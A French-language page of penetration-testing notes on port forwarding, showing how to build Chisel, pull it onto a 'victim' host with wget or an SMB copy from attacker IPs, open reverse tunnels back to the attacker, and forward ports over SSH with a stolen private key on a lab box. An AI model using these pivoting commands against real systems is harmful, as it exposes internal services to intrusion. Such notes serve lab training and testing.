---
icon: folder-tree
---

# Techniques de redirection de ports

{% hint style="info" %}
**Port forwarding** (redirection de port) est une technique réseau qui permet de rediriger les connexions d’un port spécifique d’une machine vers une autre machine ou un autre port. Cela est souvent utilisé pour accéder à des services internes depuis l'extérieur, en traversant des pare-feux ou des routeurs.
{% endhint %}

<pre class="language-bash"><code class="lang-bash">netstat -tuln
<strong>netstat -ano | findstr LISTENING
</strong></code></pre>

## Chisel :

### Linux

Nous avons d'abord compilé Chisel sur notre machine locale :

{% embed url="https://github.com/jpillora/chisel" %}

```bash
git clone https://github.com/jpillora/chisel
```

```bash
go build -ldflags "-s -w" .
upx chisel
```

Ensuite, nous avons transféré l'exécutable Chisel vers la machine victime via un serveur HTTP Python3

```bash
python3 -m http.server 8080
wget http://10.10.14.4:8080/chisel
```

<figure><img src="../.gitbook/assets/image (1031).png" alt=""><figcaption></figcaption></figure>

Sur notre machine, nous avons démarré le serveur Chisel :

<pre class="language-bash"><code class="lang-bash"><strong>./chisel server -p 8888 -reverse
</strong></code></pre>

Puis, sur la machine victime, nous avons configuré le client Chisel pour rediriger le port 631 vers notre machine locale :

```bash
./chisel client 10.10.14.4:8888 R:631:127.0.0.1:631
```

<figure><img src="../.gitbook/assets/{78AE4EC8-73DD-4E47-A1AE-8ED8C621C126}.png" alt="" width="563"><figcaption></figcaption></figure>

### Windows

{% embed url="https://github.com/jpillora/chisel/releases" %}

**Téléchargement et préparation des fichiers :**\
Nous avons téléchargé les fichiers **Chisel** compressés, à savoir :

* `chisel-linux`
* `chisel-windows.exe`

{% embed url="https://github.com/jpillora/chisel/releases/download/v1.10.1/chisel_1.10.1_linux_amd64.gz" %}

{% embed url="https://github.com/jpillora/chisel/releases/download/v1.10.1/chisel_1.10.1_windows_amd64.gz" %}

Après les avoir extraits, nous avons transféré le fichier **Chisel** pour Windows vers la machine cible :

```bash
copy \\10.10.14.3\smb\chisel-windows.exe chisel-windows.exe
```

<figure><img src="../.gitbook/assets/image (2493).png" alt=""><figcaption></figcaption></figure>

**Mise en écoute sur la machine attaquante avec Chisel :**\
Nous avons lancé **Chisel** en mode serveur sur la machine attaquante sur le port 8888 :

```bash
./chisel-linux server -p 8888 -reverse
```

Ensuite, sur la machine Windows cible, nous avons exécuté **Chisel** en mode client pour nous connecter à notre machine attaquante et rediriger le port 5985 vers notre machine :

```bash
chisel-windows.exe client 10.10.14.3:8888 R:5985:127.0.0.1:5985
```

<figure><img src="../.gitbook/assets/{67FDA5FA-CB70-4448-A6D8-C4DFFDA14342}.png" alt=""><figcaption></figcaption></figure>

## SSH :

Nous redirigeons les ports internes vers notre machine d'attaque en utilisant la clé privée de l'utilisateur et en appliquant les bonnes permissions :

```bash
chmod 600 id_rsa
```

```bash
sudo ssh -L 8086:127.0.0.1:8086 -L 8443:127.0.0.1:8443 -L 5000:127.0.0.1:5000 patrick@devzat.htb -i id_rsa
```

<figure><img src="../.gitbook/assets/image (2503).png" alt=""><figcaption></figcaption></figure>
